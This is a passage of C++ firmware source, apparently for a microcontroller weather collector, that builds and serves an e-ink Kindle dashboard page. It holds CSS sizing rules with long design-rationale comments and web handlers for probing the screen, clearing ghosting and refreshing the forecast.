    // no caption and is half again as tall as the other two, so aligning tops
    // would leave those two floating above a much larger number. The value is
    // the last thing in every cell, so bottom alignment puts all three on one
    // edge and pushes the two captions up into the space the big one does not
    // use — which is the space its missing caption gave back.
    // AND CARRIES LESS RIGHT PADDING THAN THE GRID. The top block is a
    // content-sized two-column table, so the widest headline the page draws —
    // -12.4° / 100% — is also the arrangement that leaves the indoor row its
    // narrowest. At 10 px of gutter the first cell had 90 px of content box for
    // a "21.0°" that measures 94, and .cv clips: the degree sign, on the one
    // indoor number anybody reads, simply was not drawn. 6 px is what fits it,
    // and a 6 px gutter beside a legible degree beats a 10 px one beside none.
    KD_S(".inrow td{vertical-align:bottom;padding-right:") KD_N(6)
    KD_S("px}")
    KD_S(".gv{font-size:")                    KD_N(34)
    KD_S("px}")
    // Three across is a third of half a page, which "1008 hPa" with a tendency
    // arrow after it does not fit at the two-across size. The row carries the
    // class, so a page with three in one row and two in the next sets each row
    // at the size its own width can hold.
    KD_S(".grid-3 .gv{font-size:")            KD_N(27)
    KD_S("px}")
    KD_S(".iv{font-size:")                    KD_N(31)
    KD_S("px}")
    // The first indoor field is the one the reader looks at, so it is larger by
    // TYPE and not by width — the columns stay equal, which is what keeps the
    // row aligned whether it holds three fields or two.
    // The first indoor field spends its caption's line on type instead: the
    // heading above already says which room this is, so a "TEMP" under it says
    // nothing the degree sign has not.
    KD_S(".iv-1{font-size:")                  KD_N(52)
    KD_S("px}")
    KD_S(".val-b{font-weight:700}")
    // Extra bold: the heaviest the face has, thickened by a shadow either side
    // for a face whose bold is its heaviest.
    KD_S(".val-x{font-weight:900;text-shadow:1px 0,-1px 0}")
    // White on black, for a place set that way.
    KD_S(".inv,.invp{background:#000}.inv *,.wi *{color:#fff!important}")

    // How dark a value is drawn, per place. Black is the default and carries no
    // class at all, so a page nobody has touched emits none of these.
    KD_S(".ink-d{color:#444}")
    KD_S(".ink-m{color:#777}")
    KD_S(".ink-l{color:#aaa}")

    // A unit is a footnote to its number, not a second number.
    KD_S(".unit{font-size:0.42em;font-weight:400;color:#444;letter-spacing:0}")
    // The degree, set as the design has always set it: small, at the cap line
    // rather than on the baseline. In em so that one rule serves every size on
    // the page — a pixel offset tuned on the headline is wrong on a grid cell.
    // top is relative to the DEGREE's own size, which is why 0.38 here is the
    // same proportion the fixed 12 px on a 30 px glyph was.
    KD_S(".unit-d{font-size:0.34em;vertical-align:top;line-height:1;"
         "position:relative;top:0.38em}")
    // The three-hour tendency arrow, for the place that asked for one.
    KD_S(".tend{font-size:0.5em;color:#444;letter-spacing:0;padding-left:0.15em}")

    // ── The clock ───────────────────────────────────────────────────────────
    // THE FIXED HEIGHT IS GONE, and the comment that used to justify it with
    // it: it existed to keep a divider level with the indoor block, and that
    // block now sits under the clock in the same column rather than beside it.
    // What was alignment had become 35 px of empty cell, on a page whose whole
    // budget is one 800 px screen with no scrollbar to reveal what falls off.
    KD_S(".clock{font-size:")                 KD_N(96)
    KD_S("px;line-height:")                   KD_N(100)
    KD_S("px;letter-spacing:")                KD_N(-4)
    KD_S("px}")
    KD_S(".clock-x{font-size:")               KD_N(44)
    KD_S("px;line-height:")                   KD_N(100)
    KD_S("px;color:#777;letter-spacing:0}")
    // The hairline between the clock and the indoor block. Lighter than the
    // page's section rules: it separates two things inside one column, where
    // .rule separates the columns from what is under them.
    KD_S(".inrule{border-top:")               KD_N(1)
    KD_S("px solid #d8d8d8;margin:")          KD_N(8)
    KD_S("px 0 ")                             KD_N(6)
    KD_S("px}")

    // Three rules on the page, so a few px each is what keeps the footer above
    // the fold. Measured, not guessed.
    KD_S(".rule{border-top:")                 KD_N(1)
    KD_S("px solid #aaa;margin:")             KD_N(8)
    KD_S("px 0 ")                             KD_N(6)
    KD_S("px}")
    KD_S(".sec{font-size:")                   KD_N(15)
    KD_S("px;letter-spacing:")                KD_N(4)
    KD_S("px;text-transform:uppercase;margin-bottom:") KD_N(6)
    KD_S("px;color:#777}")

    KD_S(".ico{vertical-align:top;padding-top:") KD_N(4)
    KD_S("px}")
    KD_S(".fc{font-size:")                    KD_N(31)
    KD_S("px;line-height:1.1;padding-left:")  KD_N(12)
    KD_S("px}")
    KD_S(".fc-t{font-size:")                  KD_N(33)
    KD_S("px;margin-top:")                    KD_N(1)
    KD_S("px;color:#000}")

    // Equal thirds of the right half; nowrap so a two-part daily figure never
    // breaks across lines.
    KD_S(".per{width:")                       KD_N(88)
    KD_S("px;text-align:center;vertical-align:top;white-space:nowrap;"
         "background:#f0f0f0;border-left:")   KD_N(4)
    KD_S("px solid #fff}")
    KD_S(".per-l{font-size:")                 KD_N(14)
    KD_S("px;letter-spacing:")                KD_N(2)
    KD_S("px;text-transform:uppercase;margin-bottom:") KD_N(1)
    KD_S("px;color:#777;padding-top:")        KD_N(3)
    KD_S("px}")
    KD_S(".per-t{font-size:")                 KD_N(22)
    KD_S("px;margin-top:")                    KD_N(-2)
    KD_S("px;padding-bottom:")                KD_N(5)
    KD_S("px}")

    // The firing alerts' strip, where the outdoor heading is.
    KD_S(".lab.ban,.wl .lab.ban{background:#000;color:#fff;font-weight:700;"
         "text-transform:none;letter-spacing:0;text-indent:") KD_N(6)
    KD_S("px}")
    // The alert on what the chart draws, at the right of its heading.
    KD_S(".al{float:right;background:#000;color:#fff;font-weight:700;letter-spacing:0;padding:0 ") KD_N(8)
    KD_S("px}.alr{stroke:#000;stroke-width:") KD_N(2)
    KD_S(";stroke-dasharray:")                KD_N(12)
    KD_S(" ")                                 KD_N(6)
    KD_S("}")
    KD_S(".chart{display:block;margin:")      KD_N(2)
    KD_S("px auto 0}")
    KD_S(".grid{stroke:#c4c4c4;stroke-width:") KD_N(1)
    KD_S("}.vgrid{stroke:#d5d5d5;stroke-width:") KD_N(1)
    KD_S("}.base{stroke:#777;stroke-width:")  KD_N(1)
    KD_S("}.ax{font-size:")                   KD_N(14)
    KD_S("px;fill:#777;font-family:Bookerly,Georgia,serif}")
    KD_S(".band{fill:#d8d8d8;stroke:#8f8f8f;stroke-width:") KD_N(1)
    KD_S("}.l-out{fill:none;stroke:#000;stroke-width:") KD_N(3)
    KD_S("}.l-in{fill:none;stroke:#777;stroke-width:") KD_N(2)
    KD_S(";stroke-dasharray:")                KD_N(7)
    KD_S(" ")                                 KD_N(5)
    KD_S("}")

    KD_S(".key{font-size:")                   KD_N(15)
    KD_S("px;margin-top:")                    KD_N(2)
    KD_S("px;color:#444}")
    KD_S(".key td{padding-top:")              KD_N(2)
    KD_S("px}")
    KD_S(".note{font-size:")                  KD_N(17)
    KD_S("px;font-style:italic;text-align:center;padding:") KD_N(36)
    KD_S("px 0;color:#777}")

    // Tighter under its heading than the two sections above: the strip is a
    // row of blocks, not a paragraph, and the extra gap was what pushed the
    // footer below the fold.
    KD_S(".sec-wk{margin-bottom:")            KD_N(3)
    KD_S("px}")
    KD_S(".wk{margin-top:")                   KD_N(2)
    KD_S("px}")
    KD_S(".wd{width:14.28%;text-align:center;padding:") KD_N(6)
    KD_S("px 0 ")                             KD_N(5)
    KD_S("px;background:#f4f4f4}")
    KD_S(".wd-we{background:#e4e4e4}")
    KD_S(".wd-n{font-size:")                  KD_N(14)
    KD_S("px;letter-spacing:")                KD_N(2)
    KD_S("px;text-transform:uppercase;color:#777}")
    KD_S(".wd-d{font-size:")                  KD_N(30)
    KD_S("px;line-height:1.15}")

    // Inverted rather than outlined: a filled block is the one mark that stays
    // unambiguous after e-ink dithering, where a thin ring can read as a smudge.
    KD_S(".wd-now{background:#000;color:#fff}")

    // The forecast in the week strip (appendWeekFc): the calendar's cells and
    // its heading's height, the current day framed rather than inverted.
    KD_S(".wf .wd{height:")                   KD_N(77)
    KD_S("px;vertical-align:top;padding:")    KD_N(3)
    KD_S("px 0}")
    KD_S(".wf .wd-now{background:#f4f4f4;color:#111;outline:") KD_N(3)
    KD_S("px solid #000;outline-offset:-")    KD_N(3)
    KD_S("px}")
    KD_S(".wf svg{display:block;margin:")     KD_N(2)
    KD_S("px auto}")
    KD_S(".wf-t{font-size:")                  KD_N(16)
    KD_S("px;line-height:1.15}")

    KD_S(".foot{border-top:")                 KD_N(1)
    KD_S("px solid #aaa;margin-top:")         KD_N(6)
    KD_S("px;font-size:")                     KD_N(15)
    KD_S("px;color:#555;letter-spacing:.5px}")
    KD_S(".foot td{padding-top:")             KD_N(4)
    KD_S("px}")

    // Boxed rather than underlined so the target is visible before it is
    // touched, which on a panel with no hover state is the only chance.
    //
    // SIZE, HONESTLY: this comes to 78x27 CSS px, which is about 12x4 mm on
    // any of the readers this page targets — a 300 ppi Paperwhite scaling 600
    // CSS px across 1072 device px and a 167 ppi Kindle 7 mapping them 1:1
    // work out to the same 0.15 mm per CSS px. An earlier version of this
    // comment cited "44 device px" as the guideline met; that was wrong twice
    // over. The 44 in the usual guidance is CSS px on a phone, roughly 9 mm,
    // and 4 mm is under half of it. It is reachable with an infrared touch
    // panel but it is not generous. The type inside it grew with the rest of
    // the small end of the scale, which is where the extra height went: the
    // page finishes at 778 of 800 and has none left over to make the box
    // itself taller.
    KD_S(".act{text-align:right;white-space:nowrap}")
    KD_S(".act a{display:inline-block;border:")  KD_N(1)
    KD_S("px solid #777;color:#000;text-decoration:none;padding:") KD_N(4)
    KD_S("px ")                                  KD_N(12)
    KD_S("px;margin-left:")                      KD_N(8)
    KD_S("px;font-size:")                        KD_N(15)
    KD_S("px;letter-spacing:")                   KD_N(1)
    KD_S("px;background:#f4f4f4}")

    // ── The standalone page ─────────────────────────────────────────────────
    // The forecast band is an eighth of this page, and on a collector that is
    // its own access point nothing can ever fill it. body.sa is that page: the
    // band goes, and every number in the top block grows into it.
    //
    // EMITTED UNCONDITIONALLY, as an override, rather than branched into the
    // rules above. The sheet above is the design and is replayed as plain text
    // by tools/kindle_preview and by tools/check_kindle_parity.py — a branch in
    // it would put both arms of the choice into their picture at once. A class
    // on <body> costs one attribute and keeps the sheet a statement of fact.
    //
    // Every size here has a twin in kindle/layout/600x800-standalone.conf, and
    // check_kindle_parity.py holds the two together the same way it holds the
    // design and the base layout together.
    // ── WHY A SIXTH AND NOT A THIRD ─────────────────────────────────────────
    // The band that was freed is vertical; the columns are the width they
    // always were, and every number here is limited by the column it sits in.
    // "1008 hPa" three across is 87 px of a 90 px cell at 31; "21.4°" is 110 of
    // the indoor row's first 111 at 56; "17:40" is 260 of the clock's 264 at
    // 110. A size a third larger overruns on the day the pressure goes to four
    // digits, and neither renderer wraps — the browser clips and FBInk draws
    // straight over its neighbour. The height left over becomes air, which is
    // what a panel read from across a room wants anyway.
    KD_S(".sa .lab{font-size:")               KD_N(15)
    KD_S("px}")
    KD_S(".sa .v1{font-size:")                KD_N(104)
    KD_S("px}")
    KD_S(".sa .v2{font-size:")                KD_N(57)
    KD_S("px}")
    KD_S(".sa .slash{font-size:")             KD_N(57)
    KD_S("px;padding:0 ")                     KD_N(8)
    KD_S("px;top:")                           KD_N(-6)
    KD_S("px}")
    KD_S(".sa .sub{font-size:")               KD_N(19)
    KD_S("px}")
    KD_S(".sa .gv{font-size:")                KD_N(42)
    KD_S("px}")
    KD_S(".sa .grid-3 .gv{font-size:")        KD_N(31)
    KD_S("px}")
    KD_S(".sa .iv{font-size:")                KD_N(34)
    KD_S("px}")
    KD_S(".sa .iv-1{font-size:")              KD_N(56)
    KD_S("px}")
    // The plain clock; the three styles carry their own twins in kdSkinCss(),
    // which is emitted after this and has to win against it.
    KD_S(".sa .clock{font-size:")             KD_N(110)
    KD_S("px;line-height:")                   KD_N(114)
    KD_S("px}")
    KD_S(".sa .clock-x{font-size:")           KD_N(48)
    KD_S("px;line-height:")                   KD_N(114)
    KD_S("px}")
    );

    #undef KD_S
    #undef KD_N

    // Everything above is the design and is emitted unconditionally; anything
    // the reader has chosen goes here, as overrides. See KindleSkin.h for why
    // the two are kept apart — briefly: the preview tool reconstructs the
    // sheet above by reading this source, and a branch in it would put every
    // arm of every choice into the picture at once.
    kdSkinCss(p, skin);

    // And last, the layout for what is on this page — the sizes and heights
    // KindleFlow.h worked out. After the clock style, because the clock's size
    // is one of the things it decides.
    kdFlowCss(p, rd.flow, skin.clockStyle, [](int v) { return kdPx(v); });
    if (rd.flow.wall) kdWallCss(p, skin, rd.flow);

    kdRotCss(p, rot);

    // A screen wider than the page fitted to it: the page in the middle of it.
    // Only when the screen is known — the page that never asked stays as it was.
    if (pg.screenW > pg.w) {
        p += F("body{width:"); p += pg.w; p += F("px;margin:0 auto}");
        if (rot != KROT_0) { p += F(".rot{left:"); p += (pg.screenW - pg.w) / 2; p += F("px}"); }
    }

    p += F("</style></head><body>");
    // Turned, the page is drawn upright in a box the size of the turned page
    // and the box is rotated onto the screen — see kdRotCss().
    if (rot != KROT_0) p += F("<div class=\"rot\">");

    if (rd.flow.wall) {
        appendWallBody(p, skin, now, rd);
    } else if (rd.flow.land) {
        appendLandBody(p, skin, now, rd, tOut, tIn, haveOut, haveIn);
    } else {
        // No masthead. The place name never changed and the date is carried by the
        // week strip at the foot, so the row was two lines of furniture above the
        // only two numbers the page exists to show. The top block is the masthead.
        //
        // THE SAME ELEVEN PLACES THE FBINK RENDERER DRAWS, resolved by the same call,
        // so "what is in this place" has one answer on this device rather than one
        // per screen.
        appendTopBlock(p, skin, now, rd);

        if (skin.showFlags & KSHOW_CHART)
            appendChartSection(p, rd, tOut, tIn, haveOut, haveIn, true);

#ifdef MODULE_FORECAST_ENABLED
        // Last, deliberately: the measured values are what the reader came for and
        // the forecast is the supporting note, so it reads as a footnote rather
        // than as something competing with the two temperatures.
        //
        // AND NOT AT ALL IN STANDALONE. This used to be settled at build time
        // alone, so a collector built with the module and then run on its own AP
        // served the section with a circled question mark in it — furniture, in
        // the one place on the page where the readings could have been.
        // The hours in the outlook whenever the week strip holds the days:
        // the same days twice on one page would be a strip and a half of
        // nothing new.
        if (rd.flow.forecast) appendForecastSection(p, 3, kdWeekFcOn(skin, now));
#endif

        if (skin.showFlags & KSHOW_WEEK) appendWeekStrip(p, skin, now);
    }

    // The footer carries the two manual repaints. Links rather than anything
    // scripted, so a five-way pad reaches them as readily as a fingertip. See
    // the .act rule for what the padding actually buys, and for why the size
    // is smaller than the usual touch guidance rather than meeting it.
    p += F("<table class=\"foot\"><tr><td>");
    {
        // THROUGH appendEscaped, because the note carries the AP's name and
        // that is a string somebody typed. It reaches this page the same way a
        // slot label does — see the note above appendEscaped() — and a page
        // served without authentication is not the place to make an exception
        // for a string that merely looks harmless.
        char note[96];
        kdFooterNote(note, sizeof(note));
        appendEscaped(p, note);
    }
    const String ra = kdRotArg(req, '?');
    p += F("</td><td class=\"act\"><a href=\"/kindle");
    p += ra;
    p += F("\">");
    p += kdT("refresh", "обнови");
    p += F("</a><a href=\"/kindle/clear");
    p += ra;
    p += F("\">");
    p += kdT("clear", "изчисти");
    p += F("</a>");
#ifdef MODULE_FORECAST_ENABLED
    // Not on an access point, which has no route to the provider. Offered
    // on the standalone page otherwise: a forecast six hours stale is one of
    // the things that turns the page standalone, and it is exactly the moment
    // somebody wants to ask for a fresh one.
    if (forecastModule.isEnabled() && !apModeTriggered) {
        p += F("<a href=\"/kindle/forecast");
        p += ra;
        p += F("\">");
        p += kdT("forecast", "прогноза");
        p += F("</a>");
    }
#endif
    p += F("</td></tr></table>");
    if (rot != KROT_0) p += F("</div>");
    p += F("</body></html>");

    // A String that ran out of heap stops growing and says nothing: a page
    // without its end is a page cut short, and a busy page is better.
    if (!p.endsWith("</html>")) { kdSendBusyPage(req); return; }
    KdPageResponse* res = new (std::nothrow) KdPageResponse(std::move(p), std::move(unit));
    if (!res) { kdSendBusyPage(req); return; }
    // The meta tag drives the refresh, so nothing may be served from cache: an
    // e-ink browser holding a stale page is indistinguishable from a dead
    // sensor, and there is no spinner to give the game away.
    res->addHeader("Cache-Control", "no-store");
    req->send(res);
}

// FOUR SERIES, AND THE READER CHOOSES THEM. The ring holds TrendRing::MAX_SERIES
// and each costs RAM all day, so a place's "24 h line" (KSLOTF_LINE) picks
// one rather than adding to them. In this order, while there is room: the
// desk chart's two lines (kdChartPick() — the outdoor and indoor temperatures
// unless the reader chose places), the outdoor temperature (the wall's
// headline line), the headline's own reading (its 24 h low-to-high), then in
// place order the places that asked for a line or a pressure tendency arrow,
// then the outdoor pressure and humidity.
//
// THE CHART'S LINES COME FIRST, NOT AFTER THE PLACES. Behind the headline and
// two places with a line the indoor temperature was the fifth series, never
// tracked, and the desk page's chart lost its second line with no word as to
// why.
struct KdWant { const char* id[TrendRing::MAX_SERIES]; const char* m[TrendRing::MAX_SERIES]; int n; };
static void __attribute__((noinline)) kdWant(KdWant& w, const char* id, const char* m) {
    if (w.n >= TrendRing::MAX_SERIES || !*id) return;
    for (int i = 0; i < w.n; i++)
        if (!strcmp(w.id[i], id) && !strcmp(w.m[i], m)) return;
    w.id[w.n] = id; w.m[w.n++] = m;
}

static bool s_slotsLoaded = false;   // at boot — see registerKindleDashboard()

void kindleTrackTrends(bool load) {
    if (load && configFs()) {
        kdSlotsBegin(*configFs(), outdoorSensorId(), indoorSensorId());
        s_slotsLoaded = true;
    }
    KdWant w; w.n = 0;
    KindleConfig skin = config.kindle;
    kdSkinClamp(skin);
    KdChartPick pick;
    kdChartPick(skin, pick);
    // The desk chart's two lines first, but only where a desk chart can be
    // shown: with both pages on the wall, upright, they would take two of the
    // four from the places ticked for a line.
    const bool deskChart = (skin.showFlags & KSHOW_CHART) &&
        (skin.pageStyle != KPAGE_WALL || skin.webStyle != KPAGE_WALL ||
         kdRotLandscape(skin.rotation) || kdRotLandscape(kdPageRot(skin)));
    if (deskChart)
        for (int s = 0; s < 2; s++) if (pick.on[s]) kdWant(w, pick.id[s], pick.metric[s]);
    kdWant(w, outdoorSensorId(), "temperature");
    if (kdSlots().z[KZ_HERO].used()) kdWant(w, kdSlots().z[KZ_HERO].sensorId, kdSlots().z[KZ_HERO].metric);
    for (const KindleSlot& sl : kdSlots().z)
        if (sl.used() && ((sl.flags & KSLOTF_LINE) ||
                          ((sl.flags & KSLOTF_TREND) && !strcmp(sl.metric, "pressure"))))
            kdWant(w, sl.sensorId, sl.metric);
    if (!deskChart)
        for (int s = 0; s < 2; s++) if (pick.on[s]) kdWant(w, pick.id[s], pick.metric[s]);
    kdWant(w, outdoorSensorId(), "pressure");
    kdWant(w, outdoorSensorId(), "humidity");
    trendRing.keepOnly(w.id, w.m, w.n);
    for (int i = 0; i < w.n; i++) trendRing.track(w.id[i], w.m[i]);
}

/// Whether kdSlots() is the reader's own layout, trying again when the boot
/// could not read it — see kdSlotsPending(). Every two seconds at most, inside
/// the 2.5 s the editor waits between its own tries, and
/// with a short wait for the card: this runs on the web server's task.
bool kindleSlotsReady() {
    if (!kdSlotsPending()) return true;
    static uint32_t tried = 0;
    const uint32_t ms = millis();
    if ((tried && ms - tried < 2000u) || !configFs()) return false;
    tried = ms ? ms : 1;
    kdSlotsBegin(*configFs(), outdoorSensorId(), indoorSensorId(), 200);
    if (kdSlotsPending()) return false;
    kindleTrackTrends();
    return true;
}

// ---------------------------------------------------------------------------
// GET /kindle/probe — what this reader's browser says its screen is
// ---------------------------------------------------------------------------
// The right layout width depends on what the reader's browser reports for its
// viewport and devicePixelRatio, and that is a question only the device can
// answer. Rather than guess, load this on the reader and read the numbers off.
//
// This is the one page here that uses JavaScript, because the numbers it exists
// to print are only knowable from inside the browser. It degrades: the user
// agent comes from the request header and is printed server-side, so an older
// firmware that runs nothing still tells you which browser it is.
//
// The ruler underneath needs no script at all. Each bar is a fixed pixel width
// declared under a viewport pinned to the width it is testing, so whichever bar
// reaches the right edge names the value to build with.
static void handleKindleProbe(AsyncWebServerRequest* req) {
    String p;
    p.reserve(2600);

    p += F("<!DOCTYPE html><html><head><meta charset=\"UTF-8\">"
           "<meta name=\"viewport\" content=\"width=");
    p += PAGE_W;
    // Kept plain: every byte here is flash on a build with none to spare.
    p += F("\"><title>Kindle probe</title><style>"
           "body{font:15px Georgia,serif;margin:16px}"
           ".bar{background:#ddd;border-left:2px solid #000;margin-bottom:3px;"
           "font-size:12px;white-space:nowrap}</style></head><body>");

    p += F("<p>Default width <b>");
    p += PAGE_W;
    p += F(" px</b>.</p><p id=\"r\">No JavaScript: use the bars below.</p>"
           "<script>document.getElementById('r').innerHTML="
           "'innerWidth <b>'+window.innerWidth+'</b> &middot; innerHeight <b>'"
           "+window.innerHeight+'</b><br>devicePixelRatio <b>'"
           "+(window.devicePixelRatio||1)+'</b> &middot; screen '"
           "+screen.width+'&times;'+screen.height"
           // The address to bookmark on this reader: the page laid out for the
           // screen it just reported, whatever the Device setting says.
           "+'<br><a href=\"/kindle?scr='+screen.width+'x'+screen.height+'\">"
           "/kindle?scr='+screen.width+'x'+screen.height+'</a>';</script>");

    // Server-side, so it survives a browser that will not run the script.
    p += F("<p>User agent:<br>");
    if (req->hasHeader("User-Agent")) {
        String ua = req->header("User-Agent");
        ua.replace("<", "&lt;");
        p += ua;
    } else {
        p += F("(not sent)");
    }
    p += F("</p>");

    // 320 is below anything this layout supports and 1072 is the panel's own
    // pixel count; a bar that overflows tells you as much as one that fits.
    p += F("<p>Build with the widest bar that fits:</p>");
    static const int CANDIDATES[] = { 1072, 800, 768, 700, 600, 536, 480, 400 };
    for (unsigned i = 0; i < sizeof(CANDIDATES) / sizeof(CANDIDATES[0]); i++) {
        p += F("<div class=\"bar\" style=\"width:");
        p += CANDIDATES[i];
        p += F("px\">");
        p += CANDIDATES[i];
        p += F("</div>");
    }

    p += F("<p><a href=\"/kindle\">Dashboard</a></p></body></html>");

    kdSendHtml(req, std::move(p));
}

// ---------------------------------------------------------------------------
// GET /kindle/clear — drive the panel to both extremes, then come back
// ---------------------------------------------------------------------------
// E-ink keeps a ghost of what it drew before. A page of mostly-white text and
// hairlines never asks the controller for a full waveform, so the ghost of a
// heavier layout can sit under it for hours. What clears it is driving every
// pixel to black and to white a few times, which is what the reader's own
// "refresh" does and what no ordinary page can ask for.
//
// So this is a chain of full-screen frames, alternating, each meta-refreshing
// to the next and the last one back to the dashboard. Four frames: fewer
// leaves a faint ghost of the heaviest block, more is time spent staring at a
// flashing screen for no further gain.
//
// The step is clamped rather than trusted. It arrives in a query string, so it
// is reader-supplied, and an unbounded value would let a stray link build a
// chain that never returns to the dashboard.
static void handleKindleClear(AsyncWebServerRequest* req) {
    static const int FRAMES = 4;

    int step = 1;
    if (const String* v = queryArg(req, "s")) {
        step = v->toInt();
        if (step < 1)       step = 1;
        if (step > FRAMES)  step = FRAMES;
    }

    const bool black = (step % 2) == 1;

    String p;
    p.reserve(500);
    p += F("<!DOCTYPE html><html><head><meta charset=\"UTF-8\">"
           "<meta name=\"viewport\" content=\"width=");
    p += kdPageViewW(req);
    p += F("\"><meta http-equiv=\"refresh\" content=\"1;url=/kindle");
    if (step < FRAMES) { p += F("/clear?s="); p += (step + 1); p += kdRotArg(req, '&'); }
    else p += kdRotArg(req, '?');
    p += F("\"><title>...</title><style>html,body{margin:0;padding:0;height:100%;"
           "background:");
    p += black ? F("#000") : F("#fff");
    p += F("}</style></head><body></body></html>");

    kdSendHtml(req, std::move(p));
}

#ifdef MODULE_FORECAST_ENABLED
// ---------------------------------------------------------------------------
// GET /kindle/forecast — fetch the forecast now, then come back
// ---------------------------------------------------------------------------
// The footer link on /kindle, the button on the Modules page and the tap menu
// on the panel all land here. It only asks: the fetch runs on the export task
// a moment later (see ForecastModule::requestRefresh), so the page says so and
// then waits for it: it meta-refreshes to ?w=<n>, which asks nothing and only
// looks whether the fetch is still queued or in flight, every few seconds,
// and goes back to the dashboard once it is not. Capped, so a fetch that
// hangs — two HTTPS requests at six seconds' timeout each, for OWM, at the
// worst — cannot keep the reader on this page.
//
// A GET, like /kindle/clear, because the reader's browser follows links and
// submits nothing, and the side effect is one rate-limited forecast request.
//
// ?t=1 answers in one plain line instead — "ok", "wait <s>", "off" or
// "offline" — for the panel's script and the Modules page, which have no use
// for a page. "offline" means the collector has no station link (AP mode, or
// the network is down), so nothing was queued. After "ok" those callers poll
// "pending" in /api/modules/forecast, or ?t=1&w=1, which answers "pending" or
// "done" without asking for anything.
static void handleKindleForecast(AsyncWebServerRequest* req) {
    static const int POLL_S = 3, POLL_MAX = 15;   // 45 s, the most we wait

    const bool text = req->hasParam("t");

    // ?w=<n>: a poll, not a request.
    if (const String* v = queryArg(req, "w")) {
        int step = v->toInt();
        if (step < 1)        step = 1;
        if (step > POLL_MAX) step = POLL_MAX;
        const bool busy = forecastModule.refreshPending();
        if (text) {
            kdSendText(req, busy ? "pending" : "done");
            return;
        }
        String p;
        p.reserve(420);
        p += F("<!DOCTYPE html><html><head><meta charset=\"UTF-8\">"
               "<meta name=\"viewport\" content=\"width=");
        p += kdPageViewW(req);
        p += F("\"><meta http-equiv=\"refresh\" content=\"");
        if (busy && step < POLL_MAX) {
            p += POLL_S;
            p += F(";url=/kindle/forecast?w=");
            p += (step + 1);
            p += kdRotArg(req, '&');
        } else {
            p += F("0;url=/kindle");
            p += kdRotArg(req, '?');
        }
        p += F("\"><title>...</title><style>body{margin:0;padding:40% 8% 0;"
               "font:24px sans-serif;text-align:center}</style></head><body><p>");
        p += kdT("Updating the forecast&hellip;", "Обновявам прогнозата&hellip;");
        p += F("</p></body></html>");
        kdSendHtml(req, std::move(p));
        return;
    }

    uint32_t waitS = 0;
    const auto r = forecastModule.requestRefresh(millis(), waitS);

    if (text) {
        char line[16];
        if (r == ForecastModule::REFRESH_QUEUED)       strcpy(line, "ok");
        else if (r == ForecastModule::REFRESH_WAIT)    snprintf(line, sizeof(line), "wait %lu", (unsigned long)waitS);
        else if (r == ForecastModule::REFRESH_OFFLINE) strcpy(line, "offline");
        else                                           strcpy(line, "off");
        kdSendText(req, line);
        return;
    }

    String p;
    p.reserve(560);
    p += F("<!DOCTYPE html><html><head><meta charset=\"UTF-8\">"
           "<meta name=\"viewport\" content=\"width=");
    p += kdPageViewW(req);
    p += F("\"><meta http-equiv=\"refresh\" content=\"");
    if (r == ForecastModule::REFRESH_QUEUED) {
        p += POLL_S;
        p += F(";url=/kindle/forecast?w=1");
        p += kdRotArg(req, '&');
    } else {
        p += F("4;url=/kindle");
        p += kdRotArg(req, '?');
    }
    p += F("\"><title>...</title><style>body{margin:0;padding:40% 8% 0;"
           "font:24px sans-serif;text-align:center}</style></head><body><p>");
    if (r == ForecastModule::REFRESH_QUEUED) {
        p += kdT("Updating the forecast&hellip;", "Обновявам прогнозата&hellip;");
    } else if (r == ForecastModule::REFRESH_WAIT) {
        p += kdT("Updated under a minute ago. Try again in ",
                 "Обновена е преди по-малко от минута. Опитай след ");
        p += waitS;
        p += F(" s.");
    } else if (r == ForecastModule::REFRESH_OFFLINE) {
        p += kdT("The collector is offline, so it cannot fetch a forecast.",
                 "Колекторът е без интернет и не може да изтегли прогноза.");
    } else {
        p += kdT("The forecast is off, or has no location set.",
                 "Прогнозата е изключена или няма зададено място.");
    }
    p += F("</p></body></html>");

    kdSendHtml(req, std::move(p));
}
#endif

// ORDER IS LOAD-BEARING. AsyncCallbackWebHandler::canHandle matches when the
// request URL equals its uri OR starts with uri + "/", and _attachHandler
// takes the first handler that matches, in registration order. So "/kindle"
// registered first swallows "/kindle/probe" and "/kindle/clear": both were
// silently unreachable, and the pages simply rendered the dashboard instead.
// The children go first.
void registerKindleDashboard(AsyncWebServer& server) {
    // Loaded here rather than in setup(): registration is the first moment the
    // dashboard exists as a thing, the filesystem is up by now, and it keeps
    // the sketch from needing to know that slots are a file at all.
    //
    // The two sensor ids seed the defaults, so a device that has never
    // configured a slot gets the page it had before slots existed — built from
    // whichever sensors it was already pointing at.
    //
    // Not again when setup() already did, before the pipeline started: by
    // now StorageTask holds fsMutex at times, and a load that timed out on it
    // would put the defaults over the places the boot read.
    if (!s_slotsLoaded && configFs()) kdSlotsBegin(*configFs(), outdoorSensorId(), indoorSensorId());

    // What the page asks before it reloads (KD_RELOAD_JS). A route of its own:
    // the not-found handler looks through the file system first.
    server.on("/kindle/up", HTTP_HEAD, [](AsyncWebServerRequest* req) { req->send(204); });
    server.on("/kindle/probe", HTTP_GET, handleKindleProbe);
    server.on("/kindle/clear", HTTP_GET, handleKindleClear);
#ifdef MODULE_FORECAST_ENABLED
    server.on("/kindle/forecast", HTTP_GET, handleKindleForecast);
#endif
    server.on("/kindle/data",  HTTP_GET, handleKindleData);
    // The package a reader updates itself from — docs/KINDLE_UPDATE.md §3.
    server.on("/kindle/pkg.tar", HTTP_GET, handleKindlePkgTar);
    server.on("/kindle/graph.bmp", HTTP_GET, handleKindleGraph);
    server.on("/kindle",       HTTP_GET, handleKindle);
}

#endif  // FEATURE_KINDLE_DASHBOARD
